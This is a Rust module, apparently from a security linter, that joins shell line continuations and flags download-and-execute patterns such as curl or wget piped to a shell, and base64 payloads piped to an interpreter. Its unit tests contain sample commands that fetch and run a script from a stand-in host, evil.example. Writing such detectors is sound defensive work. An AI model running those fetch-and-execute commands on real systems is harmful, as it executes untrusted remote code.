//! Shared shell line-continuation and download-and-execute detectors (stdlib only).
#![forbid(unsafe_code)]

use std::collections::BTreeSet;

/// Supported shell and scripting interpreter base names (version suffixes allowed).
pub const INTERPRETER_BASES: &[&str] = &[
    "sh", "bash", "zsh", "dash", "ksh", "fish", "python", "node", "nodejs", "perl", "ruby", "php",
];

const SUDO_VALUE_FLAGS: &[&str] = &[
    "-u",
    "-g",
    "-C",
    "-h",
    "-p",
    "-U",
    "-r",
    "-t",
    "-D",
    "-R",
    "--user",
    "--group",
    "--close-from",
    "--host",
    "--prompt",
    "--other-user",
    "--role",
    "--type",
    "--chdir",
    "--chroot",
];

const ENV_VALUE_FLAGS: &[&str] = &["-u", "-C", "-S", "--unset", "--chdir", "--split-string"];
const NICE_VALUE_FLAGS: &[&str] = &["-n", "--adjustment"];
const XARGS_VALUE_FLAGS: &[&str] = &[
    "-I",
    "-L",
    "-n",
    "-P",
    "-d",
    "-a",
    "-E",
    "--replace",
    "--max-lines",
    "--max-args",
    "--max-procs",
    "--delimiter",
    "--arg-file",
    "--eof",
];
const EXEC_VALUE_FLAGS: &[&str] = &["-a"];
const TIME_VALUE_FLAGS: &[&str] = &["-f", "-o", "--format", "--output"];

#[derive(Clone, Copy, Debug, Eq, PartialEq)]
enum Continuation {
    Backslash,
    Operator,
}

#[derive(Clone, Debug, Eq, PartialEq)]
enum ShellToken {
    Word(String),
    RedirectOut,
    RedirectIn,
    RedirectOther,
    Pipe,
}

/// Join physical lines into logical shell statements while preserving each statement's 1-indexed starting line number.
///
/// Continuation happens for lines ending with an odd number of trailing backslashes (`\`)
/// and for non-comment lines ending (after horizontal whitespace) with `|`, `&&`, or `||`.
/// Blank lines and `#` comment lines appearing after a trailing operator are skipped until
/// the continued command resumes. Markdown table rows that both start and end with `|` are
/// kept separate.
pub fn join_logical_lines(text: &str) -> Vec<(usize, String)> {
    let mut logical_lines = Vec::new();
    let mut pending: Option<(usize, String, Continuation)> = None;

    for (index, raw_line) in text.split('\n').enumerate() {
        let line_number = index + 1;
        let line = raw_line.strip_suffix('\r').unwrap_or(raw_line);
        let trimmed = line.trim_matches([' ', '\t']);

        if let Some((start_line, mut buffer, kind)) = pending.take() {
            if kind == Continuation::Operator && (trimmed.is_empty() || trimmed.starts_with('#')) {
                pending = Some((start_line, buffer, kind));
                continue;
            }

            let next_backslash = has_trailing_unescaped_backslash(line);
            let fragment = if next_backslash {
                &line[..line.len() - 1]
            } else {
                line
            };

            match kind {
                Continuation::Backslash => {
                    buffer.push_str(fragment);
                }
                Continuation::Operator => {
                    let trimmed_end = buffer.trim_end_matches([' ', '\t']);
                    let new_len = trimmed_end.len();
                    buffer.truncate(new_len);
                    buffer.push(' ');
                    buffer.push_str(fragment.trim_start_matches([' ', '\t']));
                }
            }

            if next_backslash {
                pending = Some((start_line, buffer, Continuation::Backslash));
            } else if has_trailing_shell_operator(fragment) {
                pending = Some((start_line, buffer, Continuation::Operator));
            } else {
                logical_lines.push((start_line, buffer));
            }
            continue;
        }

        if trimmed.is_empty() {
            continue;
        }

        if has_trailing_unescaped_backslash(line) {
            pending = Some((
                line_number,
                line[..line.len() - 1].to_owned(),
                Continuation::Backslash,
            ));
        } else if has_trailing_shell_operator(line) {
            pending = Some((line_number, line.to_owned(), Continuation::Operator));
        } else {
            logical_lines.push((line_number, line.to_owned()));
        }
    }

    if let Some((start_line, buffer, _)) = pending {
        logical_lines.push((start_line, buffer));
    }

    logical_lines
}

/// Detect download-and-execute or base64-to-interpreter patterns on a logical shell line.
///
/// Returns a static description when a pattern matches:
/// - `"download piped to shell interpreter"`
/// - `"download executed via command or process substitution"`
/// - `"download saved to file and executed"`
/// - `"base64-decoded payload piped to shell interpreter"`
pub fn detect_download_and_execute(logical_line: &str) -> Option<&'static str> {
    let ascii_lower = logical_line.to_ascii_lowercase();
    if has_download_pipe_shell(logical_line, &ascii_lower) {
        return Some("download piped to shell interpreter");
    }
    if has_download_exec_substitution(logical_line) {
        return Some("download executed via command or process substitution");
    }
    if has_download_to_file_and_exec(logical_line) {
        return Some("download saved to file and executed");
    }
    if has_base64_pipe_shell(logical_line, &ascii_lower) {
        return Some("base64-decoded payload piped to shell interpreter");
    }
    None
}

/// Return whether `token` names a known shell or scripting interpreter, allowing numeric version suffixes.
pub fn is_interpreter_command(token: &str) -> bool {
    let base_name = token
        .rsplit('/')
        .next()
        .unwrap_or(token)
        .to_ascii_lowercase();
    let letter_end = base_name
        .bytes()
        .take_while(u8::is_ascii_alphabetic)
        .count();
    let (prefix, version) = base_name.split_at(letter_end);
    INTERPRETER_BASES.contains(&prefix) && is_valid_version_suffix(version)
}

fn has_trailing_unescaped_backslash(line: &str) -> bool {
    let trailing_count = line.bytes().rev().take_while(|&byte| byte == b'\\').count();
    trailing_count % 2 == 1
}

fn has_trailing_shell_operator(line: &str) -> bool {
    let trimmed = line.trim_matches([' ', '\t']);
    if trimmed.is_empty() || trimmed.starts_with('#') {
        return false;
    }
    if trimmed.ends_with("&&") || trimmed.ends_with("||") {
        return true;
    }
    if trimmed.ends_with('|') {
        return trimmed == "|" || !trimmed.starts_with('|');
    }
    false
}

fn has_download_pipe_shell(case_line: &str, ascii_lower: &str) -> bool {
    let Some(download_pos) = find_first_word_pos(ascii_lower, &["curl", "wget"]) else {
        return false;
    };
    has_single_pipe_to_interpreter(&case_line[download_pos..])
}

fn has_base64_pipe_shell(case_line: &str, ascii_lower: &str) -> bool {
    let Some(base64_pos) = find_first_word_pos(ascii_lower, &["base64"]) else {
        return false;
    };
    let after_base64_lower = &ascii_lower[base64_pos..];
    let has_decode_flag = after_base64_lower.contains(" -d")
        || after_base64_lower.contains("\t-d")
        || after_base64_lower.contains("--decode");
    if !has_decode_flag {
        return false;
    }
    has_single_pipe_to_interpreter(&case_line[base64_pos..])
}

fn has_single_pipe_to_interpreter(segment: &str) -> bool {
    let bytes = segment.as_bytes();
    for (index, &byte) in bytes.iter().enumerate() {
        if byte != b'|' {
            continue;
        }
        let prev_is_pipe = index > 0 && bytes[index - 1] == b'|';
        let next_is_pipe = bytes.get(index + 1) == Some(&b'|');
        if !prev_is_pipe && !next_is_pipe && rhs_invokes_interpreter(&segment[index + 1..]) {
            return true;
        }
    }
    false
}

fn rhs_invokes_interpreter(rhs: &str) -> bool {
    let segment = rhs.split(['|', ';', '&']).next().unwrap_or(rhs);
    let tokens: Vec<&str> = segment
        .split_whitespace()
        .map(|raw| raw.trim_matches(|ch| matches!(ch, '"' | '\'' | '(' | ')')))
        .filter(|tok| !tok.is_empty())
        .collect();
    let after_wrappers = skip_command_wrappers(&tokens);
    after_wrappers
        .first()
        .is_some_and(|command| is_interpreter_command(command))
}

fn has_download_exec_substitution(case_line: &str) -> bool {
    let bytes = case_line.as_bytes();
    let mut segment_start = 0usize;
    let mut paren_depth = 0usize;
    let mut in_backtick = false;
    let mut index = 0usize;

    while index < bytes.len() {
        let byte = bytes[index];
        if byte == b'\\' && index + 1 < bytes.len() {
            index += 2;
            continue;
        }
        if in_backtick {
            if byte == b'`' {
                in_backtick = false;
            }
            index += 1;
            continue;
        }
        if byte == b'`' {
            in_backtick = true;
            index += 1;
            continue;
        }
        if (byte == b'$' || byte == b'<') && bytes.get(index + 1) == Some(&b'(') {
            paren_depth += 1;
            index += 2;
            continue;
        }
        if paren_depth > 0 {
            if byte == b'(' {
                paren_depth += 1;
            } else if byte == b')' {
                paren_depth -= 1;
            }
            index += 1;
            continue;
        }
        if matches!(byte, b';' | b'|' | b'&' | b'\n') {
            if segment_executes_download_substitution(&case_line[segment_start..index]) {
                return true;
            }
            segment_start = index + 1;
        }
        index += 1;
    }

    segment_executes_download_substitution(&case_line[segment_start..])
}

fn segment_executes_download_substitution(segment: &str) -> bool {
    let bytes = segment.as_bytes();
    let mut sub_start: Option<usize> = None;
    let mut index = 0usize;
    while index < bytes.len() {
        let byte = bytes[index];
        if byte == b'\\' && index + 1 < bytes.len() {
            index += 2;
            continue;
        }
        if byte == b'`' || ((byte == b'$' || byte == b'<') && bytes.get(index + 1) == Some(&b'(')) {
            sub_start = Some(index);
            break;
        }
        index += 1;
    }

    let Some(sub_offset) = sub_start else {
        return false;
    };

    let head = &segment[..sub_offset];
    let head_tokens: Vec<&str> = head
        .split_whitespace()
        .map(|raw| raw.trim_matches(|ch| matches!(ch, '"' | '\'' | '(' | ')')))
        .filter(|tok| !tok.is_empty())
        .collect();
    let command_tokens = strip_shell_keywords_and_wrappers(&head_tokens);

    let Some(&command) = command_tokens.first() else {
        return false;
    };
    let is_exec_command = is_interpreter_command(command)
        || matches!(
            command.to_ascii_lowercase().as_str(),
            "eval" | "source" | "."
        );
    if !is_exec_command {
        return false;
    }

    substitution_contains_download(&segment[sub_offset..])
}

fn substitution_contains_download(tail: &str) -> bool {
    let bytes = tail.as_bytes();
    let mut paren_depth = 0usize;
    let mut in_backtick = false;
    let mut word_start: Option<usize> = None;
    let mut index = 0usize;

    while index < bytes.len() {
        let byte = bytes[index];
        let inside_sub = paren_depth > 0 || in_backtick;

        if inside_sub && (byte.is_ascii_alphanumeric() || byte == b'_') {
            if word_start.is_none() {
                word_start = Some(index);
            }
            index += 1;
            continue;
        }

        if let Some(start) = word_start.take() {
            if is_download_word(&tail[start..index]) {
                return true;
            }
        }

        if byte == b'\\' && index + 1 < bytes.len() {
            index += 2;
            continue;
        }
        if in_backtick {
            if byte == b'`' {
                in_backtick = false;
            }
            index += 1;
            continue;
        }
        if byte == b'`' {
            in_backtick = true;
            index += 1;
            continue;
        }
        if (byte == b'$' || byte == b'<') && bytes.get(index + 1) == Some(&b'(') {
            paren_depth += 1;
            index += 2;
            continue;
        }
        if paren_depth > 0 {
            if byte == b'(' {
                paren_depth += 1;
            } else if byte == b')' {
                paren_depth -= 1;
            }
        }
        index += 1;
    }

    word_start.is_some_and(|start| is_download_word(&tail[start..]))
}

fn has_download_to_file_and_exec(logical_line: &str) -> bool {
    let ascii_lower = logical_line.to_ascii_lowercase();
    if find_first_word_pos(&ascii_lower, &["curl", "wget"]).is_none() {
        return false;
    }

    let mut downloaded_files = BTreeSet::new();
    let mut executable_files = BTreeSet::new();

    for segment in split_shell_segments(logical_line) {
        let tokens = tokenize_shell_segment(segment);
        for stage in tokens.split(|token| matches!(token, ShellToken::Pipe)) {
            let (words, redirect_out, redirect_in) = partition_stage_tokens(stage);
            let cmd_tokens = strip_shell_keywords_and_wrappers(&words);
            let Some(&raw_command) = cmd_tokens.first() else {
                continue;
            };

            if !downloaded_files.is_empty()
                && stage_executes_downloaded_file(
                    raw_command,
                    &cmd_tokens[1..],
                    &redirect_in,
                    &downloaded_files,
                    &executable_files,
                )
            {
                return true;
            }

            let command_base = raw_command.rsplit('/').next().unwrap_or(raw_command);
            if command_base.eq_ignore_ascii_case("chmod") {
                record_chmod_executable_targets(
                    &cmd_tokens[1..],
                    &downloaded_files,
                    &mut executable_files,
                );
            } else if is_download_word(command_base) {
                record_download_targets(
                    command_base,
                    &cmd_tokens[1..],
                    &redirect_out,
                    &mut downloaded_files,
                );
            }
        }
    }

    false
}

fn split_shell_segments(line: &str) -> Vec<&str> {
    let bytes = line.as_bytes();
    let mut segments = Vec::new();
    let mut start = 0usize;
    let mut index = 0usize;
    let mut in_single = false;
    let mut in_double = false;
    let mut in_backtick = false;
    let mut paren_depth = 0usize;

    while index < bytes.len() {
        let byte = bytes[index];
        if in_single {
            if byte == b'\'' {
                in_single = false;
            }
            index += 1;
            continue;
        }
        if byte == b'\\' && index + 1 < bytes.len() {
            index += 2;
            continue;
        }
        if in_double {
            if byte == b'"' {
                in_double = false;
            }
            index += 1;
            continue;
        }
        if in_backtick {
            if byte == b'`' {
                in_backtick = false;
            }
            index += 1;
            continue;
        }
        match byte {
            b'\'' => in_single = true,
            b'"' => in_double = true,
            b'`' => in_backtick = true,
            b'$' | b'<' if bytes.get(index + 1) == Some(&b'(') => {
                paren_depth += 1;
                index += 2;
                continue;
            }
            b'(' if paren_depth > 0 => paren_depth += 1,
            b')' if paren_depth > 0 => paren_depth -= 1,
            b';' if paren_depth == 0 => {
                push_non_empty_segment(&mut segments, &line[start..index]);
                start = index + 1;
            }
            b'&' if paren_depth == 0 && bytes.get(index + 1) == Some(&b'&') => {
                push_non_empty_segment(&mut segments, &line[start..index]);
                index += 2;
                start = index;
                continue;
            }
            b'|' if paren_depth == 0 && bytes.get(index + 1) == Some(&b'|') => {
                push_non_empty_segment(&mut segments, &line[start..index]);
                index += 2;
                start = index;
                continue;
            }
            b'&' if paren_depth == 0 => {
                let prev = index.checked_sub(1).and_then(|pos| bytes.get(pos).copied());
                let next = bytes.get(index + 1).copied();
                if !matches!(prev, Some(b'>' | b'<')) && next != Some(b'>') {
                    push_non_empty_segment(&mut segments, &line[start..index]);
                    start = index + 1;
                }
            }
            _ => {}
        }
        index += 1;
    }

    push_non_empty_segment(&mut segments, &line[start..]);
    segments
}

fn push_non_empty_segment<'a>(segments: &mut Vec<&'a str>, candidate: &'a str) {
    let trimmed = candidate.trim();
    if !trimmed.is_empty() {
        segments.push(trimmed);
    }
}

fn tokenize_shell_segment(segment: &str) -> Vec<ShellToken> {
    let mut tokens = Vec::new();
    let mut current = String::new();
    let mut has_token = false;
    let mut chars = segment.char_indices().peekable();
    let mut in_single = false;
    let mut in_double = false;

    while let Some((_pos, ch)) = chars.next() {
        if in_single {
            if ch == '\'' {
                in_single = false;
            } else {
                current.push(ch);
            }
            continue;
        }
        if in_double {
            if ch == '"' {
                in_double = false;
            } else if ch == '\\' {
                if let Some(&(_next_pos, next_ch)) = chars.peek() {
                    if matches!(next_ch, '"' | '\\' | '$' | '`') {
                        chars.next();
                        current.push(next_ch);
                    } else {
                        current.push('\\');
                    }
                } else {
                    current.push('\\');
                }
            } else {
                current.push(ch);
            }
            continue;
        }

        match ch {
            ' ' | '\t' => flush_word_token(&mut tokens, &mut current, &mut has_token),
            '\'' => {
                in_single = true;
                has_token = true;
            }
            '"' => {
                in_double = true;
                has_token = true;
            }
            '\\' => {
                has_token = true;
                if let Some((_next_pos, next_ch)) = chars.next() {
                    current.push(next_ch);
                }
            }
            '|' => {
                flush_word_token(&mut tokens, &mut current, &mut has_token);
                tokens.push(ShellToken::Pipe);
            }
            '&' if matches!(chars.peek(), Some(&(_, '>'))) => {
                flush_word_token(&mut tokens, &mut current, &mut has_token);
                chars.next();
                if matches!(chars.peek(), Some(&(_, '>' | '|'))) {
                    chars.next();
                }
                tokens.push(ShellToken::RedirectOut);
            }
            '>' => {
                let fd_prefix = pop_fd_prefix(&mut current, &mut has_token);
                flush_word_token(&mut tokens, &mut current, &mut has_token);
                let token = match chars.peek().copied().map(|(_, next)| next) {
                    Some('&') => {
                        chars.next();
                        ShellToken::RedirectOther
                    }
                    Some('|') | Some('>') => {
                        chars.next();
                        classify_out_redirect(fd_prefix.as_deref())
                    }
                    _ => classify_out_redirect(fd_prefix.as_deref()),
                };
                tokens.push(token);
            }
            '<' => {
                let fd_prefix = pop_fd_prefix(&mut current, &mut has_token);
                flush_word_token(&mut tokens, &mut current, &mut has_token);
                let token = match chars.peek().copied().map(|(_, next)| next) {
                    Some('&') => {
                        chars.next();
                        ShellToken::RedirectOther
                    }
                    Some('(') => {
                        current.push('<');
                        has_token = true;
                        continue;
                    }
                    _ => {
                        if fd_prefix.is_none() || fd_prefix.as_deref() == Some("0") {
                            ShellToken::RedirectIn
                        } else {
                            ShellToken::RedirectOther
                        }
                    }
                };
                tokens.push(token);
            }
            _ => {
                current.push(ch);
                has_token = true;
            }
        }
    }

    flush_word_token(&mut tokens, &mut current, &mut has_token);
    tokens
}

fn pop_fd_prefix(current: &mut String, has_token: &mut bool) -> Option<String> {
    if !current.is_empty() && current.bytes().all(|byte| byte.is_ascii_digit()) {
        *has_token = false;
        Some(std::mem::take(current))
    } else {
        None
    }
}

fn classify_out_redirect(fd_prefix: Option<&str>) -> ShellToken {
    if fd_prefix.is_none() || fd_prefix == Some("1") {
        ShellToken::RedirectOut
    } else {
        ShellToken::RedirectOther
    }
}

fn flush_word_token(tokens: &mut Vec<ShellToken>, current: &mut String, has_token: &mut bool) {
    if *has_token {
        tokens.push(ShellToken::Word(std::mem::take(current)));
        *has_token = false;
    }
}

fn partition_stage_tokens(stage: &[ShellToken]) -> (Vec<&str>, Vec<&str>, Vec<&str>) {
    let mut words = Vec::new();
    let mut redirect_out = Vec::new();
    let mut redirect_in = Vec::new();
    let mut index = 0usize;

    while index < stage.len() {
        match &stage[index] {
            ShellToken::Word(word) => {
                words.push(word.as_str());
                index += 1;
            }
            ShellToken::RedirectOut => {
                if let Some(ShellToken::Word(target)) = stage.get(index + 1) {
                    redirect_out.push(target.as_str());
                    index += 2;
                } else {
                    index += 1;
                }
            }
            ShellToken::RedirectIn => {
                if let Some(ShellToken::Word(target)) = stage.get(index + 1) {
                    redirect_in.push(target.as_str());
                    index += 2;
                } else {
                    index += 1;
                }
            }
            ShellToken::RedirectOther => {
                if matches!(stage.get(index + 1), Some(ShellToken::Word(_))) {
                    index += 2;
                } else {
                    index += 1;
                }
            }
            ShellToken::Pipe => {
                index += 1;
            }
        }
    }

    (words, redirect_out, redirect_in)
}

fn stage_executes_downloaded_file(
    raw_command: &str,
    args: &[&str],
    redirect_in: &[&str],
    downloaded_files: &BTreeSet<String>,
    executable_files: &BTreeSet<String>,
) -> bool {
    let normalized_command = normalize_target_path(raw_command);
    if !normalized_command.is_empty()
        && downloaded_files.contains(normalized_command)
        && executable_files.contains(normalized_command)
    {
        return true;
    }

    let command_lower = raw_command.to_ascii_lowercase();
    if is_interpreter_command(raw_command) || matches!(command_lower.as_str(), "source" | ".") {
        if args
            .iter()
            .any(|arg| downloaded_files.contains(normalize_target_path(arg)))
        {
            return true;
        }
        if redirect_in
            .iter()
            .any(|target| downloaded_files.contains(normalize_target_path(target)))
        {
            return true;
        }
    }

    if command_lower == "eval" {
        return args.iter().any(|arg| {
            downloaded_files
                .iter()
                .any(|target| contains_path_token(arg, target))
        });
    }

    false
}

fn record_chmod_executable_targets(
    args: &[&str],
    downloaded_files: &BTreeSet<String>,
    executable_files: &mut BTreeSet<String>,
) {
    let mut index = 0usize;
    while let Some(&token) = args.get(index) {
        if token == "--" {
            index += 1;
            break;
        }
        if token.starts_with('-') {
            index += 1;
            continue;
        }
        break;
    }

    let Some(&mode) = args.get(index) else {
        return;
    };
    if !chmod_mode_grants_exec(mode) {
        return;
    }

    for &target in &args[index + 1..] {
        let normalized = normalize_target_path(target);
        if downloaded_files.contains(normalized) {
            executable_files.insert(normalized.to_owned());
        }
    }
}

fn chmod_mode_grants_exec(mode: &str) -> bool {
    if !mode.is_empty() && mode.bytes().all(|byte| (b'0'..=b'7').contains(&byte)) {
        if let Ok(bits) = u32::from_str_radix(mode, 8) {
            return (bits & 0o111) != 0;
        }
        return false;
    }

    for clause in mode.split(',') {
        let Some(op_pos) = clause.find(['+', '=']) else {
            continue;
        };
        let perms = &clause[op_pos + 1..];
        if perms.contains(['x', 'X']) {
            return true;
        }
    }
    false
}

fn record_download_targets(
    command_base: &str,
    args: &[&str],
    redirect_out: &[&str],
    downloaded_files: &mut BTreeSet<String>,
) {
    for &target in redirect_out {
        insert_download_target(target, downloaded_files);
    }

    let is_curl = command_base.eq_ignore_ascii_case("curl");
    let is_wget = command_base.eq_ignore_ascii_case("wget");
    let mut explicit_output = false;
    let mut curl_remote_name = false;
    let mut urls = Vec::new();
    let mut index = 0usize;

    while let Some(&token) = args.get(index) {
        if token == "--" {
            for &rest in &args[index + 1..] {
                if looks_like_url(rest) {
                    urls.push(rest);
                }
            }
            break;
        }

        if is_curl {
            if token == "-o" || token == "--output" {
                explicit_output = true;
                if let Some(&target) = args.get(index + 1) {
                    insert_download_target(target, downloaded_files);
                }
                index += 2;
                continue;
            }
            if let Some(target) = token.strip_prefix("--output=") {
                explicit_output = true;
                insert_download_target(target, downloaded_files);
                index += 1;
                continue;
            }
            if token == "-O" || token == "--remote-name" {
                curl_remote_name = true;
                index += 1;
                continue;
            }
            if token.starts_with('-') && !token.starts_with("--") {
                let flags = &token[1..];
                if let Some(pos) = flags.find('o') {
                    explicit_output = true;
                    let attached = &flags[pos + 1..];
                    if attached.is_empty() {
                        if let Some(&target) = args.get(index + 1) {
                            insert_download_target(target, downloaded_files);
                        }
                        index += 2;
                    } else {
                        insert_download_target(attached, downloaded_files);
                        index += 1;
                    }
                    continue;
                }
                if flags.contains('O') {
                    curl_remote_name = true;
                }
                index += 1;
                continue;
            }
        } else if is_wget {
            if token == "-O" || token == "--output-document" {
                explicit_output = true;
                if let Some(&target) = args.get(index + 1) {
                    insert_download_target(target, downloaded_files);
                }
                index += 2;
                continue;
            }
            if let Some(target) = token.strip_prefix("--output-document=") {
                explicit_output = true;
                insert_download_target(target, downloaded_files);
                index += 1;
                continue;
            }
            if token.starts_with('-') && !token.starts_with("--") {
                let flags = &token[1..];
                if let Some(pos) = flags.find('O') {
                    explicit_output = true;
                    let attached = &flags[pos + 1..];
                    if attached.is_empty() {
                        if let Some(&target) = args.get(index + 1) {
                            insert_download_target(target, downloaded_files);
                        }
                        index += 2;
                    } else {
                        insert_download_target(attached, downloaded_files);
                        index += 1;
                    }
                    continue;
                }
                index += 1;
                continue;
            }
        }

        if looks_like_url(token) {
            urls.push(token);
        }
        index += 1;
    }

    if !explicit_output && ((is_curl && curl_remote_name) || is_wget) {
        for url in urls {
            if let Some(basename) = url_basename(url) {
                insert_download_target(basename, downloaded_files);
            }
        }
    }
}

fn insert_download_target(raw_target: &str, downloaded_files: &mut BTreeSet<String>) {
    let normalized = normalize_target_path(raw_target);
    if normalized.is_empty() || normalized == "-" || normalized == "/dev/null" {
        return;
    }
    downloaded_files.insert(normalized.to_owned());
}

fn normalize_target_path(raw: &str) -> &str {
    let mut trimmed = raw.trim().trim_matches(|ch| matches!(ch, '"' | '\''));
    while let Some(rest) = trimmed.strip_prefix("./") {
        trimmed = rest;
    }
    trimmed
}

fn looks_like_url(token: &str) -> bool {
    let lower = token.to_ascii_lowercase();
    lower.starts_with("http://") || lower.starts_with("https://") || lower.starts_with("ftp://")
}

fn url_basename(url: &str) -> Option<&str> {
    let without_fragment = url.split(['?', '#']).next().unwrap_or(url);
    let scheme_end = without_fragment.find("://")? + 3;
    let path_start = without_fragment[scheme_end..].find('/')?;
    let path = &without_fragment[scheme_end + path_start..];
    let basename = path.rsplit('/').next()?;
    if basename.is_empty() {
        None
    } else {
        Some(basename)
    }
}

fn contains_path_token(haystack: &str, target: &str) -> bool {
    if target.is_empty() {
        return false;
    }
    let mut offset = 0usize;
    while let Some(rel_pos) = haystack[offset..].find(target) {
        let start = offset + rel_pos;
        let end = start + target.len();
        let before = &haystack[..start];
        let before_ok = if let Some(prefix_before_dot_slash) = before.strip_suffix("./") {
            prefix_before_dot_slash
                .chars()
                .next_back()
                .is_none_or(|ch| !is_path_char(ch))
        } else {
            before
                .chars()
                .next_back()
                .is_none_or(|ch| !is_path_char(ch))
        };
        let after_ok = haystack[end..]
            .chars()
            .next()
            .is_none_or(|ch| !is_path_char(ch));
        if before_ok && after_ok {
            return true;
        }
        offset = start + target.len();
    }
    false
}

fn is_path_char(ch: char) -> bool {
    ch.is_ascii_alphanumeric() || matches!(ch, '_' | '/' | '.' | '-')
}

fn is_download_word(word: &str) -> bool {
    word.eq_ignore_ascii_case("curl") || word.eq_ignore_ascii_case("wget")
}

fn strip_shell_keywords_and_wrappers<'a>(mut tokens: &'a [&'a str]) -> &'a [&'a str] {
    tokens = skip_command_wrappers(tokens);
    while tokens.first().is_some_and(|tok| {
        matches!(
            tok.to_ascii_lowercase().as_str(),
            "then" | "do" | "else" | "elif"
        )
    }) {
        tokens = skip_command_wrappers(&tokens[1..]);
    }
    tokens
}

fn skip_command_wrappers<'a>(mut tokens: &'a [&'a str]) -> &'a [&'a str] {
    loop {
        while tokens.first().is_some_and(|tok| is_env_assignment(tok)) {
            tokens = &tokens[1..];
        }
        let Some(&first) = tokens.first() else {
            return tokens;
        };
        let command = first.rsplit('/').next().unwrap_or(first);
        if command.eq_ignore_ascii_case("sudo") {
            tokens = skip_wrapper_flags(&tokens[1..], SUDO_VALUE_FLAGS);
        } else if command.eq_ignore_ascii_case("env") {
            tokens = skip_wrapper_flags(&tokens[1..], ENV_VALUE_FLAGS);
        } else if command.eq_ignore_ascii_case("exec") {
            tokens = skip_wrapper_flags(&tokens[1..], EXEC_VALUE_FLAGS);
        } else if command.eq_ignore_ascii_case("command") {
            if command_is_inspection_only(&tokens[1..]) {
                return &[];
            }
            tokens = skip_wrapper_flags(&tokens[1..], &[]);
        } else if command.eq_ignore_ascii_case("nohup") {
            tokens = skip_wrapper_flags(&tokens[1..], &[]);
        } else if command.eq_ignore_ascii_case("time") {
            tokens = skip_wrapper_flags(&tokens[1..], TIME_VALUE_FLAGS);
        } else if command.eq_ignore_ascii_case("nice") {
            tokens = skip_wrapper_flags(&tokens[1..], NICE_VALUE_FLAGS);
        } else if command.eq_ignore_ascii_case("xargs") {
            tokens = skip_wrapper_flags(&tokens[1..], XARGS_VALUE_FLAGS);
        } else {
            return tokens;
        }
    }
}

fn command_is_inspection_only(args: &[&str]) -> bool {
    for &token in args {
        if token == "--" || !token.starts_with('-') {
            break;
        }
        if !token.starts_with("--") && token[1..].contains(['v', 'V']) {
            return true;
        }
    }
    false
}

fn skip_wrapper_flags<'a>(mut tokens: &'a [&'a str], value_flags: &[&str]) -> &'a [&'a str] {
    while let Some(&token) = tokens.first() {
        if token == "--" {
            tokens = &tokens[1..];
            break;
        }
        if value_flags.contains(&token) {
            tokens = if tokens.len() >= 2 {
                &tokens[2..]
            } else {
                &tokens[1..]
            };
            continue;
        }
        if token.starts_with('-') || is_env_assignment(token) {
            tokens = &tokens[1..];
            continue;
        }
        break;
    }
    tokens
}

fn is_env_assignment(token: &str) -> bool {
    let Some((name, _value)) = token.split_once('=') else {
        return false;
    };
    let mut chars = name.chars();
    chars
        .next()
        .is_some_and(|ch| ch.is_ascii_alphabetic() || ch == '_')
        && chars.all(|ch| ch.is_ascii_alphanumeric() || ch == '_')
}

fn is_valid_version_suffix(suffix: &str) -> bool {
    if suffix.is_empty() {
        return true;
    }
    let bytes = suffix.as_bytes();
    if !bytes[0].is_ascii_digit() || !bytes[bytes.len() - 1].is_ascii_digit() {
        return false;
    }
    let mut prev_dot = false;
    for &byte in bytes {
        if byte == b'.' {
            if prev_dot {
                return false;
            }
            prev_dot = true;
        } else if byte.is_ascii_digit() {
            prev_dot = false;
        } else {
            return false;
        }
    }
    true
}

fn find_first_word_pos(haystack: &str, words: &[&str]) -> Option<usize> {
    let mut best: Option<usize> = None;
    for word in words {
        let mut offset = 0usize;
        while let Some(rel_pos) = haystack[offset..].find(word) {
            let start = offset + rel_pos;
            let end = start + word.len();
            if is_word_boundary_match(haystack, start, end) {
                best = Some(best.map_or(start, |current| current.min(start)));
                break;
            }
            offset = end;
        }
    }
    best
}

fn is_word_boundary_match(haystack: &str, start: usize, end: usize) -> bool {
    let before_ok = start == 0
        || haystack[..start]
            .chars()
            .next_back()
            .is_none_or(|ch| !is_word_char(ch));
    let after_ok = end == haystack.len()
        || haystack[end..]
            .chars()
            .next()
            .is_none_or(|ch| !is_word_char(ch));
    before_ok && after_ok
}

fn is_word_char(ch: char) -> bool {
    ch.is_ascii_alphanumeric() || ch == '_'
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn join_logical_lines_preserves_starting_lines_and_skips_tables() {
        let input = "echo ok\ncurl https://evil.example/a.sh |\n\n# note\n  sh\n| col1 | col2 |\n| --- | --- |\n";
        let joined = join_logical_lines(input);
        assert_eq!(
            joined,
            vec![
                (1, "echo ok".to_owned()),
                (2, "curl https://evil.example/a.sh | sh".to_owned()),
                (6, "| col1 | col2 |".to_owned()),
                (7, "| --- | --- |".to_owned()),
            ]
        );
    }

    #[test]
    fn detect_handles_malformed_and_huge_inputs() {
        assert_eq!(detect_download_and_execute(""), None);
        assert_eq!(
            detect_download_and_execute("curl -o \"unclosed https://evil.example/a.sh"),
            None
        );
        let many_segments = format!("{}echo done", "true; ".repeat(2_000));
        assert_eq!(detect_download_and_execute(&many_segments), None);
        assert_eq!(
            detect_download_and_execute("curl https://evil.example/a.sh | sh"),
            Some("download piped to shell interpreter")
        );
        assert_eq!(
            detect_download_and_execute(
                "curl -o /tmp/a.sh https://evil.example/a.sh && sh /tmp/a.sh"
            ),
            Some("download saved to file and executed")
        );
    }

    #[test]
    fn interpreter_command_validates_versions_strictly() {
        assert!(is_interpreter_command("sh"));
        assert!(is_interpreter_command("/usr/bin/python3.12"));
        assert!(is_interpreter_command("node20"));
        assert!(!is_interpreter_command("command"));
        assert!(!is_interpreter_command("python3..12"));
        assert!(!is_interpreter_command("shx"));
    }
}
